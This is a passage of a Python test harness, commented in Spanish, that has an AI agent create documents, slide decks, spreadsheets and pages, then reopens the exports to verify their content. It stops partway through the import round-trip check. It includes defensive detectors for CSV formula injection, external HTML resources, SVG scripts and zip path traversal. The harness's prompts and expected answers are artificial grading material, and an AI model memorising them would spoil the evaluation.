#!/usr/bin/env python3
"""artifacts_real (R3): pide al agente REAL entregables con la herramienta de artefactos y verifica los archivos exportados POR CONTENIDO.

12 entregables (documento con tabla, informe, presentación de 8 diapositivas, presentación con gráfico/tabla, hoja con fórmulas, hoja con pestañas,
panel de datos DuckDB, página interactiva, pizarra, diseño, documento largo, presentación con texto largo). Para cada uno: ¿creó el artefacto correcto?,
¿cumple lo pedido?, y cada formato exportado se REABRE con python-docx / openpyxl / python-pptx / pypdf / lxml / PIL y se comprueba (estructura, textos,
fórmulas vivas, pérdidas declaradas frente a no declaradas, huella de fidelidad). Si hay `soffice` (LibreOffice) convierte docx/pptx/xlsx a PDF con un
perfil temporal, cuenta páginas y comprueba que los textos salen en un renderizador ajeno al producto; recalcula las fórmulas del xlsx.
Además, sin modelo: importadores con archivos reales generados (xlsx con fórmulas, docx con imágenes/tablas/enlaces, pdf con tablas, pptx, csv) y sus
límites (bomba zip, tamaño, XXE, PDF cifrado, corrupto, inyección de fórmulas CSV), con tiempo y memoria.

--fake: un «oráculo» crea los artefactos directamente (valida el andamiaje y los verificadores, incluida la ida y vuelta de importación) y se hace una
tarea de humo contra la app con el servidor falso. Sin red. Todo en HOME/datos temporales.
"""
from __future__ import annotations

import csv
import io
import json
import os
import re
import resource
import shutil
import subprocess
import sys
import tempfile
import time
import zipfile
from pathlib import Path

from scripts.real import _r3, rt

MODULE = {"name": "artifacts_real", "profiles": ["quick", "full"], "needs": ["ollama"],
          "est_minutes": {"quick": 12, "full": 60},
          "help": "12 entregables reales con el agente + verificación por contenido de docx/pptx/xlsx/pdf/html/svg/png, soffice opcional, importadores y límites."}

ROOT = Path(__file__).resolve().parents[2]

# ───────────────────────────── datos y entregables ─────────────────────────────
PORTATILES = [("Aero 14", "16 GB", "1200", "12 h"), ("Brisa 15", "8 GB", "700", "9 h"), ("Cima 13", "32 GB", "1900", "15 h"), ("Duna 16", "16 GB", "1000", "10 h")]
LOREM = ("La organización necesita revisar sus procedimientos de seguridad cada trimestre para asegurar que las copias se restauran correctamente, que los accesos "
         "están justificados y que las incidencias se registran con detalle suficiente para aprender de ellas y evitar su repetición en el futuro cercano {n}.")


def ventas_rows(n: int = 40) -> list[list]:
    regs, prods = ["Norte", "Sur", "Este", "Oeste"], [f"P{i}" for i in range(1, 9)]
    return [[f"2025-{1 + i % 12:02d}-{1 + i % 27:02d}", regs[i % 4], prods[(i * 3) % 8], 10 + (i * 37) % 90] for i in range(n)]


def ventas_csv() -> str:
    return "fecha,region,producto,importe\n" + "\n".join(",".join(str(x) for x in r) for r in ventas_rows()) + "\n"


def md_doc_tabla() -> str:
    t = "| Modelo | RAM | Precio | Autonomía |\n|---|---|---|---|\n" + "\n".join("| " + " | ".join(r) + " |" for r in PORTATILES)
    return f"Este documento compara cuatro portátiles según memoria, precio y autonomía.\n\n{t}\n"


def md_informe() -> str:
    return ("# Plan de contingencia\n\nResumen del plan para los próximos seis meses.\n\n## Objetivo\n\nReducir el tiempo de recuperación a menos de una hora.\n\n"
            "## Pasos\n\n- Inventariar los sistemas críticos\n- Definir el responsable de cada sistema\n- Probar la restauración cada mes\n- Documentar los resultados\n- Revisar el plan cada trimestre\n\n"
            "## Comprobación\n\n```\nrestic check --read-data\n```\n")


def outline8() -> list[dict]:
    t = [("Qué es la regla 3-2-1", ["Tres copias de los datos", "Dos soportes distintos", "Una copia fuera de casa"]),
         ("Por qué falla una sola copia", ["El disco se estropea", "El ransomware cifra todo", "Un borrado accidental"]),
         ("Tres copias", ["Original más dos copias", "Automáticas y programadas"]), ("Dos soportes", ["Disco externo", "Almacenamiento en red"]),
         ("Una copia fuera", ["Servicio cifrado", "Casa de un familiar"]), ("Probar la restauración", ["Restaurar un archivo cada mes", "Anotar el tiempo que tarda"]),
         ("Resumen", ["Automatiza las copias", "Comprueba que restauran"])]
    return [{"title": a, "bullets": b} for a, b in t]


def slides_grafico() -> dict:
    return {"title": "Resultados anuales", "theme": {"primary": "#3B5BDB", "background": "#FFFFFF", "text": "#1F2937", "master": "claro"},
            "slides": [{"layout": "title", "title": "Resultados anuales"},
                       {"layout": "chart", "title": "Ventas por trimestre", "chart": {"kind": "bar", "categories": ["T1", "T2", "T3", "T4"], "series": [{"name": "Ventas", "values": [10, 14, 9, 20]}]}},
                       {"layout": "table", "title": "Detalle por producto", "table": {"header": ["Producto", "Unidades"], "rows": [["Alfa", "120"], ["Beta", "80"], ["Gamma", "45"]]}},
                       {"layout": "quote", "title": "Conclusión", "quote": "Crecemos con calidad y sin prisas."}]}


def sheet_formulas() -> dict:
    return {"columns": 4, "rows": [["Producto", "Unidades", "Precio", "Importe"], ["Lápiz", 10, 0.5, "=B2*C2"], ["Cuaderno", 4, 2.5, "=B3*C3"], ["Mochila", 2, 20, "=B4*C4"], ["Total", "", "", "=SUM(D2:D4)"]]}


def sheet_tabs() -> dict:
    return {"version": 2, "active": 0, "sheets": [
        {"name": "Ingresos", "columns": 2, "rows": [["Mes", "Importe"], ["Ene", 100], ["Feb", 120], ["Total", "=SUM(B2:B3)"]]},
        {"name": "Gastos", "columns": 2, "rows": [["Mes", "Importe"], ["Ene", 60], ["Feb", 70], ["Total", "=SUM(B2:B3)"]]},
        {"name": "Resumen", "columns": 2, "rows": [["Beneficio", "=Ingresos!B4-Gastos!B4"]]}]}


def data_panel() -> dict:
    return {"source": "ventas.csv", "widgets": [
        {"id": "w1", "kind": "stat", "title": "Total", "sql": "SELECT SUM(importe) AS total FROM data"},
        {"id": "w2", "kind": "bar", "title": "Por región", "sql": "SELECT region, SUM(importe) AS total FROM data GROUP BY region ORDER BY region"},
        {"id": "w3", "kind": "table", "title": "Top 5 productos", "sql": "SELECT producto, SUM(importe) AS total FROM data GROUP BY producto ORDER BY total DESC LIMIT 5"}]}


PAGE_HTML = ("<main><h1>Contador de clics</h1><p>Valor: <span id=\"v\">0</span></p><button id=\"b\">Sumar</button>"
             "<script>var n=0;document.getElementById('b').addEventListener('click',function(){n+=1;document.getElementById('v').textContent=n})</script></main>")
IDEAS = ["Recoger requisitos", "Diseñar la solución", "Implementar", "Probar con usuarios", "Corregir fallos", "Publicar la versión"]
SVG = ('<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 300" width="400" height="300"><rect x="0" y="0" width="400" height="300" fill="#3b5bdb"/>'
       '<text x="30" y="150" fill="#ffffff" font-size="32">Oferta de verano</text><circle cx="330" cy="60" r="30" fill="#ffd43b"/></svg>')


def slides_largo() -> dict:
    sl = [{"layout": "title", "title": "Revisión trimestral"}]
    for i in range(1, 6):
        bl = [f"Punto {i}.{j}: " + ("palabra " * (9 if j < 3 else 15)).strip() for j in range(1, 5)]       # 3.º y 4.º superan el límite de 110 caracteres del producto
        sl.append({"layout": "bullets", "title": f"Bloque {i}", "bullets": bl})
    return {"title": "Revisión trimestral", "theme": {"primary": "#3B5BDB", "background": "#FFFFFF", "text": "#1F2937", "master": "claro"}, "slides": sl}


def md_largo() -> str:
    parts = []
    for s in range(1, 4):
        parts.append(f"## Sección {s}\n")
        parts += [LOREM.format(n=f"{s}.{i}") + "\n" for i in range(1, 11)]
    return "# Informe extenso de seguridad\n\n" + "\n".join(parts)


def deliverables() -> list[dict]:
    pre = "Usa la herramienta artifact_create. "
    return [
        {"id": "doc_tabla", "kind": "docs", "quick": True, "title": "Comparativa de portátiles", "fmts": ["docx", "pdf", "md", "html", "json"], "soffice": ["docx"],
         "prompt": pre + "Crea un documento titulado «Comparativa de portátiles»: una frase de introducción y una tabla con las columnas Modelo, RAM, Precio y Autonomía con estas 4 filas: "
                   + "; ".join(" | ".join(r) for r in PORTATILES) + ". Después expórtalo a docx y a pdf.",
         "make": lambda d: {"markdown": md_doc_tabla()}, "must": ["Modelo", "Autonomía"] + [c for r in PORTATILES for c in r],
         "expect": {"tables": 1, "table_rows": 5, "min_pages": 1}},
        {"id": "doc_informe", "kind": "docs", "quick": False, "title": "Plan de contingencia", "fmts": ["docx", "pdf", "md", "html"], "soffice": [],
         "prompt": pre + "Crea un documento «Plan de contingencia» con una sección «Objetivo» (un párrafo), una sección «Pasos» con una lista de 5 viñetas y una sección «Comprobación» con un bloque de código que contenga: restic check --read-data. Expórtalo a docx.",
         "make": lambda d: {"markdown": md_informe()}, "must": ["Objetivo", "Pasos", "Inventariar los sistemas críticos", "Revisar el plan cada trimestre", "Comprobación", "restic check --read-data"],
         "expect": {"headings": 3, "min_pages": 1}},
        {"id": "deck8", "kind": "slides", "quick": True, "title": "Copias de seguridad 3-2-1", "fmts": ["pptx", "pdf", "html", "json"], "soffice": ["pptx"],
         "prompt": pre + "Crea una presentación de EXACTAMENTE 8 diapositivas (portada + 7) titulada «Copias de seguridad 3-2-1» sobre la regla 3-2-1, con viñetas cortas en cada una. Expórtala a pptx.",
         "make": lambda d: {"title": "Copias de seguridad 3-2-1", "outline": outline8()}, "must": ["Qué es la regla 3-2-1", "Probar la restauración", "Disco externo"],
         "expect": {"slides": 8, "min_pages": 8}},
        {"id": "deck_grafico", "kind": "slides", "quick": False, "title": "Resultados anuales", "fmts": ["pptx", "pdf"], "soffice": [],
         "prompt": pre + "Crea una presentación «Resultados anuales» con 4 diapositivas: portada, un gráfico de barras «Ventas por trimestre» (T1=10, T2=14, T3=9, T4=20, serie «Ventas»), una tabla «Detalle por producto» (Alfa 120, Beta 80, Gamma 45; columnas Producto y Unidades) y una cita «Crecemos con calidad y sin prisas.». Expórtala a pptx.",
         "make": lambda d: {"content": slides_grafico()}, "must": ["T1", "T4", "Ventas", "Producto", "Alfa", "Gamma", "Crecemos con calidad y sin prisas."],
         "expect": {"slides": 4, "charts": 1, "pptx_tables": 1}},
        {"id": "hoja_formulas", "kind": "sheet", "quick": True, "title": "Presupuesto", "fmts": ["xlsx", "csv", "json"], "soffice": ["xlsx"],
         "prompt": pre + "Crea una hoja «Presupuesto» con columnas Producto, Unidades, Precio, Importe y filas Lápiz 10 0,5; Cuaderno 4 2,5; Mochila 2 20. Importe es una FÓRMULA (Unidades*Precio) en cada fila y debajo una fila Total con =SUM del Importe. Expórtala a xlsx.",
         "make": lambda d: {"content": sheet_formulas()}, "must": ["Producto", "Lápiz", "Cuaderno", "Mochila", "Total"],
         "expect": {"formulas": 4, "values": {"D5": 55.0}, "csv_has": ["55"]}},
        {"id": "hoja_pestanas", "kind": "sheet", "quick": False, "title": "Finanzas", "fmts": ["xlsx"], "soffice": [],
         "prompt": pre + "Crea una hoja «Finanzas» con tres pestañas: Ingresos (Ene 100, Feb 120 y Total con =SUM), Gastos (Ene 60, Feb 70 y Total con =SUM) y Resumen con Beneficio = Ingresos!B4-Gastos!B4. Expórtala a xlsx.",
         "make": lambda d: {"content": sheet_tabs()}, "must": ["Ingresos", "Gastos", "Beneficio", "Ene", "Feb"],
         "expect": {"sheets": ["Ingresos", "Gastos", "Resumen"], "formulas": 3, "values": {"Resumen!B1": 90.0}}},
        {"id": "datos_duckdb", "kind": "data", "quick": True, "title": "Panel de ventas", "fmts": ["json", "csv"], "soffice": [], "needs_csv": True,
         "prompt": pre + "En la carpeta hay ventas.csv (fecha, region, producto, importe). Crea un panel de datos (tipo data, source «ventas.csv») con 3 widgets, cada uno con su SQL sobre la tabla «data»: una estadística (stat) con el importe total, un gráfico de barras (bar) con el importe por región y una tabla (table) con el top 5 de productos por importe.",
         "make": lambda d: {"content": data_panel()}, "must": [], "expect": {"widgets": 3, "data_total": True}},
        {"id": "pagina", "kind": "page", "quick": True, "title": "Contador", "fmts": ["html", "json"], "soffice": [],
         "prompt": pre + "Crea una página interactiva (tipo page) titulada «Contador» con un título «Contador de clics», el valor actual y un botón «Sumar» que suma 1 al pulsarlo. Sin librerías ni recursos externos.",
         "make": lambda d: {"content": {"html": PAGE_HTML, "libs": ["andromeda-page"], "downloads": []}}, "must": ["Contador de clics", "Sumar"], "expect": {"html_button": True, "html_no_external": True}},
        {"id": "pizarra", "kind": "whiteboard", "quick": False, "title": "Flujo del proyecto", "fmts": ["svg", "png", "html", "json"], "soffice": [],
         "prompt": pre + "Crea una pizarra (tipo whiteboard) «Flujo del proyecto» con 6 ideas enlazadas en orden: " + "; ".join(IDEAS) + ".",
         "make": lambda d: {"ideas": IDEAS, "title": "Flujo del proyecto"}, "must": IDEAS, "expect": {"nodes": 6, "edges": 5}},
        {"id": "diseno_post", "kind": "design", "quick": False, "title": "Cartel de verano", "fmts": ["png", "svg", "pdf", "zip", "html"], "soffice": [],
         "prompt": pre + "Crea un diseño (tipo design) con la plantilla «post», titulado «Cartel de verano», cuyo texto de título sea «Oferta de verano» (cambia la capa de texto con artifact_patch si hace falta). Expórtalo a png.",
         "make": lambda d: {"content": {"tokens": {}, "artboards": [__import__("app.artifacts.kinds.design_layers", fromlist=["x"]).board_from_size("post", "Oferta de verano")]}}, "must": ["Oferta de verano"],
         "expect": {"artboards": 1}},
        {"id": "doc_largo", "kind": "docs", "quick": False, "title": "Informe extenso de seguridad", "fmts": ["docx", "pdf"], "soffice": ["docx"],
         "prompt": pre + "Crea un documento «Informe extenso de seguridad» con 3 secciones (Sección 1, 2 y 3) de 10 párrafos de unas 40 palabras cada una sobre revisión de seguridad trimestral. Expórtalo a docx y pdf.",
         "make": lambda d: {"markdown": md_largo()}, "must": ["Sección 1", "Sección 3", "1.1.", "3.10."], "expect": {"min_pages": 3, "pages_agree": True}},
        {"id": "deck_largo", "kind": "slides", "quick": False, "title": "Revisión trimestral", "fmts": ["pptx", "pdf"], "soffice": ["pptx"],
         "prompt": pre + "Crea una presentación «Revisión trimestral» de 6 diapositivas (portada + 5 «Bloque 1»…«Bloque 5») con 4 viñetas por bloque; las dos últimas viñetas de cada bloque deben ser frases largas (unos 150 caracteres). Después ejecuta artifact_check y arregla lo que marque.",
         "make": lambda d: {"content": slides_largo()}, "must": ["Bloque 1", "Bloque 5", "Punto 1.1"], "expect": {"slides": 6, "check_clean": True}},
    ]


# ───────────────────────────── utilidades ─────────────────────────────
def _n(s) -> str:
    return re.sub(r"\s+", "", str(s)).lower()


def rss_mb() -> float:
    v = resource.getrusage(resource.RUSAGE_SELF).ru_maxrss
    return v / (1024 * 1024) if sys.platform == "darwin" else v / 1024


def soffice_bin() -> str | None:
    b = shutil.which("soffice") or shutil.which("libreoffice")
    if b:
        return b
    for p in ("/Applications/LibreOffice.app/Contents/MacOS/soffice", os.path.expanduser("~/Applications/LibreOffice.app/Contents/MacOS/soffice")):
        if os.path.exists(p):
            return p
    return None


class Soffice:
    """LibreOffice sin cabeza con un PERFIL TEMPORAL (no toca el del usuario)."""

    def __init__(self, work: Path, enabled: bool = True):
        self.bin = soffice_bin() if enabled else None
        self.profile = work / "lo_profile"
        self.n = 0

    def convert(self, src: Path, fmt: str, outdir: Path, timeout: float = 120.0) -> tuple[Path | None, float, str]:
        if not self.bin:
            return None, 0.0, "soffice no disponible"
        outdir.mkdir(parents=True, exist_ok=True)
        t0 = time.perf_counter()
        try:
            r = subprocess.run([self.bin, f"-env:UserInstallation=file://{self.profile}", "--headless", "--norestore", "--convert-to", fmt, "--outdir", str(outdir), str(src)],
                               capture_output=True, timeout=timeout, text=True, env={**os.environ, "HOME": str(self.profile.parent)})
        except subprocess.TimeoutExpired:
            return None, time.perf_counter() - t0, f"soffice excedió {timeout:.0f} s"
        out = outdir / (src.stem + "." + fmt.split(":")[0])
        self.n += 1
        return (out if out.exists() else None), time.perf_counter() - t0, (r.stderr or r.stdout or "")[-200:]


def pdf_text_pages(data: bytes) -> tuple[list[str], int]:
    from pypdf import PdfReader
    rd = PdfReader(io.BytesIO(data))
    return [(p.extract_text() or "") for p in rd.pages], len(rd.pages)


# ───────────────────────────── crear y exportar ─────────────────────────────
def create_oracle(store, d: dict):
    from app.artifacts import kinds
    spec = d["make"](d)
    k = kinds.get(d["kind"])
    if "markdown" in spec:
        content = k.from_markdown(spec["markdown"], d["title"])
    elif "outline" in spec:
        from app.artifacts.kinds.slides import from_outline
        content = from_outline(spec["title"], spec["outline"])
    elif "ideas" in spec:
        from app.artifacts.kinds.board import flow_nodes
        n, e = flow_nodes(spec["ideas"])
        content = {"nodes": n, "edges": e, "groups": []}
    else:
        content = spec["content"]
    return store.create(d["kind"], d["title"], content, actor="oracle")


def export_fmt(store, aid: str, fmt: str) -> dict:
    from app.artifacts import export_fidelity as fid
    fid.take_report()
    t0 = time.perf_counter()
    try:
        data, mime, name = store.export(aid, fmt)
        err = None
    except Exception as exc:                                              # noqa: BLE001
        data, mime, name, err = None, "", "", f"{type(exc).__name__}: {exc}"
        err_cls = type(exc).__name__
    else:
        err_cls = None
    return {"data": data, "name": name, "err": err, "err_cls": err_cls, "s": time.perf_counter() - t0, "report": fid.take_report()}


def check_content(art: dict, d: dict, *, oracle: bool) -> list[dict]:
    """Lo PEDIDO: estructura del artefacto según el entregable (independiente de los formatos)."""
    from app.artifacts import check as ck
    out: list[dict] = []
    ex, c = d["expect"], art["content"]

    def chk(n, ok, det=""):
        out.append({"check": n, "ok": bool(ok), "detail": det})
    if art["type"] != d["kind"]:
        chk("tipo_correcto", False, f"es {art['type']}, se pedía {d['kind']}")
        return out
    chk("tipo_correcto", True)
    dump = json.dumps(c, ensure_ascii=False)
    if d["kind"] != "data" and d["must"]:
        miss = [m for m in d["must"] if _n(m) not in _n(dump)]
        chk("contenido_pedido_en_el_artefacto", not miss, "faltan: " + "; ".join(miss[:5]) if miss else f"{len(d['must'])} textos presentes")
    if "slides" in ex and d["kind"] == "slides":
        n = len(c.get("slides", []))
        chk("n_diapositivas", n == ex["slides"], f"{n} (pedidas {ex['slides']})")
    if ex.get("charts") and d["kind"] == "slides":
        chk("grafico_en_diapositivas", sum(s.get("layout") == "chart" for s in c["slides"]) >= 1)
    if ex.get("pptx_tables") and d["kind"] == "slides":
        chk("tabla_en_diapositivas", sum(s.get("layout") == "table" for s in c["slides"]) >= 1)
    if d["kind"] == "docs" and "tables" in ex:
        tb = [b for b in c["blocks"] if b.get("type") == "table"]
        chk("tabla_en_documento", len(tb) == ex["tables"] and any(len(b.get("rows", [])) + 1 == ex["table_rows"] for b in tb), f"tablas={len(tb)} filas={[len(b.get('rows', [])) + 1 for b in tb]}")
    if d["kind"] == "docs" and "headings" in ex:
        h = sum(b.get("type") == "heading" for b in c["blocks"])
        chk("encabezados", h >= ex["headings"], f"{h}")
    if d["kind"] == "whiteboard":
        chk("nodos_y_conectores", len(c.get("nodes", [])) >= ex["nodes"] and len(c.get("edges", [])) >= ex["edges"], f"nodos={len(c.get('nodes', []))} conectores={len(c.get('edges', []))}")
    if d["kind"] == "design":
        chk("artboards", len(c.get("artboards", [])) >= ex["artboards"])
    if d["kind"] == "data":
        ws = c.get("widgets", [])
        chk("widgets", len(ws) == ex["widgets"] and {w.get("kind") for w in ws} >= {"stat", "bar", "table"}, f"{[w.get('kind') for w in ws]}")
        chk("fuente_local", str(c.get("source", "")).endswith("ventas.csv"), str(c.get("source")))
    if d["kind"] == "sheet":
        if "formulas" in ex:
            cells = [v for s in (c.get("sheets") or [{"rows": c.get("rows", [])}]) for r in s["rows"] for v in r]
            nf = sum(isinstance(v, str) and v.startswith("=") for v in cells)
            chk("formulas_en_el_artefacto", nf >= ex["formulas"], f"{nf} fórmulas (mín. {ex['formulas']})")
        if "sheets" in ex:
            names = [s.get("name") for s in c.get("sheets", [])]
            chk("pestañas", names == ex["sheets"], str(names))
    if d["kind"] in ("sheet", "slides", "design", "docs"):
        try:
            res = ck.check(art)
            ov = [f for f in res["findings"] if f["rule"] == "text_overflow"]
            if ex.get("check_clean") and oracle:
                chk("detector_texto_largo_marca_lo_largo", len(ov) >= 4, f"{len(ov)} hallazgos text_overflow (el oráculo tiene viñetas largas a propósito)")
            else:
                chk("artifact_check_sin_errores", res["ok"], f"{res['errors']} errores, {res['warnings']} avisos: " + "; ".join(f"{f['rule']}@{f['where']}" for f in res["findings"][:3]))
        except Exception as exc:                                          # noqa: BLE001
            chk("artifact_check_funciona", False, f"{type(exc).__name__}: {exc}")
    return out


def refresh_data(store, aid: str, root: Path) -> dict:
    from app.artifacts import data_refresh as dr
    art = store.get(aid)
    job = dr.begin(aid, art["content"])
    return dr.run(job, store, art, root)


def _numbers(o):
    if isinstance(o, bool):
        return
    if isinstance(o, (int, float)):
        yield float(o)
    elif isinstance(o, dict):
        for v in o.values():
            yield from _numbers(v)
    elif isinstance(o, (list, tuple)):
        for v in o:
            yield from _numbers(v)
    elif isinstance(o, str):
        try:
            yield float(o)
        except ValueError:
            pass


def check_data(res: dict) -> list[dict]:
    out: list[dict] = []
    rows = ventas_rows()
    total = float(sum(r[3] for r in rows))
    by_reg = {}
    for r in rows:
        by_reg[r[1]] = by_reg.get(r[1], 0.0) + r[3]
    ws = res.get("widgets", [])
    errs = [w.get("id") for w in ws if w.get("error")]
    out.append({"check": "widgets_sin_error", "ok": not errs and len(ws) == 3, "detail": f"{len(ws)} widgets, con error: {errs}"})
    nums = [set(round(x, 2) for x in _numbers({k: v for k, v in w.items() if k not in ("query", "updated_at")})) for w in ws]
    out.append({"check": "total_correcto", "ok": bool(nums) and round(total, 2) in nums[0], "detail": f"esperado {total:.0f}; w1 tiene {sorted(nums[0])[:4] if nums else '-'}"})
    out.append({"check": "por_region_correcto", "ok": len(nums) > 1 and all(round(v, 2) in nums[1] for v in by_reg.values()), "detail": f"esperado {by_reg}"})
    top = sorted(((sum(r[3] for r in rows if r[2] == p), p) for p in {r[2] for r in rows}), reverse=True)[:5]
    out.append({"check": "top5_correcto", "ok": len(nums) > 2 and all(round(float(v), 2) in nums[2] for v, _ in top), "detail": f"esperado {top}"})
    return out


# ───────────────────────────── inspección por formato ─────────────────────────────
def inspect_format(art: dict, fmt: str, data: bytes, d: dict, work: Path, sof: Soffice, use_sof: bool, native_pages: dict) -> tuple[list[dict], dict]:
    from app.artifacts import export_fidelity as fid
    checks: list[dict] = []
    info: dict = {}
    ex = d["expect"]

    def chk(n, ok, det=""):
        checks.append({"check": n, "ok": ok if ok is None else bool(ok), "detail": det})
    chk("no_vacio", len(data) > 20, f"{len(data)} bytes")
    text = ""
    if fmt not in ("png", "zip"):
        try:
            text = fid.extract_text(fmt, data)
        except Exception as exc:                                          # noqa: BLE001
            chk("se_reabre", False, f"{type(exc).__name__}: {exc}")
            return checks, info
        chk("se_reabre", True)
    if fmt in ("docx", "pdf", "pptx", "md", "html") and d["kind"] in ("docs", "slides", "page"):
        chk("titulo_en_el_archivo", True if _n(d["title"]) in _n(text) else None, "" if _n(d["title"]) in _n(text) else f"el título «{d['title']}» no aparece (observación, no falla el entregable)")
    if fmt in ("docx", "pdf", "pptx", "xlsx", "md", "html", "csv", "json", "svg") and d["must"]:
        miss = [m for m in d["must"] if _n(m) not in _n(text)]
        chk("textos_pedidos_en_el_archivo", not miss, "faltan: " + "; ".join(miss[:5]) if miss else f"{len(d['must'])} textos presentes")
    if fmt == "docx":
        from docx import Document
        doc = Document(io.BytesIO(data))
        info["tablas"] = len(doc.tables)
        if "tables" in ex:
            chk("docx_tabla_con_filas", len(doc.tables) == ex["tables"] and any(len(t.rows) == ex["table_rows"] for t in doc.tables), f"tablas={len(doc.tables)} filas={[len(t.rows) for t in doc.tables]}")
        if "headings" in ex:
            h = sum(1 for p in doc.paragraphs if p.style is not None and p.style.name.lower().startswith(("heading", "título", "titulo")))
            chk("docx_encabezados_con_estilo", h >= ex["headings"], f"{h} párrafos con estilo de encabezado")
    elif fmt == "pdf":
        pages, n = pdf_text_pages(data)
        info["paginas"] = n
        native_pages[(d["id"], "pdf")] = n
        chk("pdf_paginas", n >= ex.get("min_pages", 1), f"{n} páginas (mín. {ex.get('min_pages', 1)})")
    elif fmt == "pptx":
        from pptx import Presentation
        pr = Presentation(io.BytesIO(data))
        info["diapositivas"] = len(pr.slides)
        if "slides" in ex:
            chk("pptx_n_diapositivas", len(pr.slides) == ex["slides"], f"{len(pr.slides)} (pedidas {ex['slides']})")
        if ex.get("charts"):
            chk("pptx_grafico_nativo", sum(1 for s in pr.slides for sh in s.shapes if getattr(sh, "has_chart", False) and sh.has_chart) >= 1)
        if ex.get("pptx_tables"):
            chk("pptx_tabla_nativa", sum(1 for s in pr.slides for sh in s.shapes if getattr(sh, "has_table", False) and sh.has_table) >= 1)
    elif fmt == "xlsx":
        from openpyxl import load_workbook
        wb = load_workbook(io.BytesIO(data))
        nf = sum(1 for ws in wb.worksheets for row in ws.iter_rows() for c in row if c.data_type == "f")
        info["formulas"] = nf
        info["pestañas"] = len(wb.worksheets)
        if "formulas" in ex:
            chk("xlsx_formulas_vivas", nf >= ex["formulas"], f"{nf} celdas con fórmula (mín. {ex['formulas']}); si es 0 el producto exporta solo valores")
        if "sheets" in ex:
            chk("xlsx_pestañas", wb.sheetnames == ex["sheets"], str(wb.sheetnames))
        if ex.get("values"):
            if not (use_sof and sof.bin):
                chk("xlsx_formulas_recalculadas_con_soffice", None, "omitido: sin soffice o perfil rápido")
            else:
                p = work / f"{d['id']}.xlsx"
                p.write_bytes(data)
                out, secs, msg = sof.convert(p, "xlsx", work / "recalc")
                info["soffice_s"] = secs
                if out is None:
                    chk("xlsx_formulas_recalculadas_con_soffice", None, f"soffice no convirtió: {msg}")
                else:
                    wv = load_workbook(out, data_only=True)
                    bad = []
                    for ref, want in ex["values"].items():
                        sh, cell = ref.split("!") if "!" in ref else (wv.sheetnames[0], ref)
                        got = wv[sh][cell].value
                        if not isinstance(got, (int, float)) or abs(got - want) > 1e-6:
                            bad.append(f"{ref}={got!r} (esperado {want})")
                    chk("xlsx_formulas_recalculadas_con_soffice", not bad, "; ".join(bad) or "valores recalculados correctos")
    elif fmt == "csv":
        rows = list(csv.reader(io.StringIO(text)))
        info["filas"] = len(rows)
        for s in ex.get("csv_has", []):
            chk(f"csv_contiene_{s}", s in text, "")
        evil = [r for r in rows for v in r if v[:1] in ("=", "+", "@") and len(v) > 1]
        chk("csv_sin_inyeccion_de_formulas", not evil, f"{len(evil)} celdas que empiezan por = + @" if evil else "")
    elif fmt == "html":
        low = text.lower()
        raw = data.decode("utf-8", "replace").lower()
        ext = re.findall(r"""(?:src|href|action)\s*=\s*["']\s*(?:https?:)?//[^"']+""", raw) + re.findall(r"url\(\s*[\"']?https?:", raw)
        chk("html_sin_recursos_externos", not ext, "; ".join(ext[:3]))
        chk("html_con_csp", "content-security-policy" in raw, "autocontenido y con CSP restrictiva" if "content-security-policy" in raw else "sin <meta http-equiv=Content-Security-Policy>")
        if d["kind"] != "page":
            chk("html_sin_scripts", "<script" not in raw, "")
        if ex.get("html_button"):
            chk("html_tiene_boton", "<button" in raw and "<script" in raw, "")
        del low
    elif fmt == "svg":
        from lxml import etree
        root = etree.fromstring(data, etree.XMLParser(resolve_entities=False, no_network=True))
        names = {etree.QName(e).localname.lower() for e in root.iter() if isinstance(e.tag, str)}
        chk("svg_sin_script_ni_foreignobject", not ({"script", "foreignobject"} & names), "")
    elif fmt == "png":
        from PIL import Image
        im = Image.open(io.BytesIO(data))
        im.load()
        lo, hi = im.convert("L").getextrema()
        info["png"] = f"{im.size[0]}x{im.size[1]}"
        chk("png_no_en_blanco", im.size[0] >= 16 and im.size[1] >= 16 and lo != hi, f"{im.size} extremos de gris {lo}-{hi}")
    elif fmt == "zip":
        names = zipfile.ZipFile(io.BytesIO(data)).namelist()
        chk("zip_sin_rutas_peligrosas", names and not any(n.startswith(("/", "..")) or "/../" in n for n in names), f"{len(names)} entradas")
    elif fmt == "json":
        try:
            json.loads(data)
            chk("json_valido", True)
        except ValueError as exc:
            chk("json_valido", False, str(exc))
    # renderizador ajeno
    if fmt in ("docx", "pptx") and fmt in d["soffice"] and use_sof:
        if not sof.bin:
            chk("soffice_render", None, "omitido: soffice no está instalado (`brew install --cask libreoffice`)")
        else:
            p = work / f"{d['id']}.{fmt}"
            p.write_bytes(data)
            out, secs, msg = sof.convert(p, "pdf", work / "pdf_soffice")
            info["soffice_s"] = secs
            if out is None:
                chk("soffice_render", None, f"soffice no convirtió: {msg}")
            else:
                pages, n = pdf_text_pages(out.read_bytes())
                info["soffice_paginas"] = n
                miss = [m for m in d["must"] if _n(m) not in _n(" ".join(pages))]
                chk("soffice_textos_en_el_pdf", not miss, "faltan: " + "; ".join(miss[:5]) if miss else f"{n} páginas; textos presentes en un renderizador ajeno")
                if fmt == "pptx" and "slides" in ex:
                    chk("soffice_una_pagina_por_diapositiva", n == ex["slides"], f"{n} páginas para {ex['slides']} diapositivas")
                if ex.get("pages_agree"):
                    nat = native_pages.get((d["id"], "pdf"))
                    if nat:
                        chk("paginas_docx_soffice_vs_pdf_nativo", abs(n - nat) <= max(1, 0.4 * max(n, nat)), f"docx→soffice {n} páginas; PDF nativo del producto {nat}")
    return checks, info


# ───────────────────────────── ida y vuelta de importación ─────────────────────────────
def roundtrip(art: dict, d: dict, fmt: str, data: bytes) -> dict:
    from app.artifacts.importers import ImportRejected, import_file
    if not d["must"]:
        return {"check": f"importa_de_vuelta_{fmt}", "ok": None, "detail": "sin textos de referencia"}
    try:
        r = import_file(f"x.{fmt}", data)
    except ImportRejected as exc:
        return {"check": f"importa_de_vuelta_{fmt}", "ok": False, "detail": f"rechazado ({exc.code}): {exc}"[:200]}
    except Exception as exc:                                              # noqa: BLE001
        return {"check": f"importa_de_vuelta_{fmt}", "ok": False, "detail": f"excepción no controlada {type(exc).__name__}: {exc}"[:200]}
    dump = json.dumps(r["content"], ensure_ascii=False)
    miss = [m for m in d["must"] if _n(m) not in _n(dump)]
    ratio = 1 - len(miss) / len(d["must"])
    extra = ""
    ok = ratio >= 0.9
    declared_loss = bool(r["report"]["dropped"] or r["report"]["warnings"])
    if not ok and declared_loss:
        ok = None                                                         # pérdida DECLARADA en el informe de importación: no es un fallo, se anota
    if fmt == "xlsx" and d["expect"].get("formulas"):
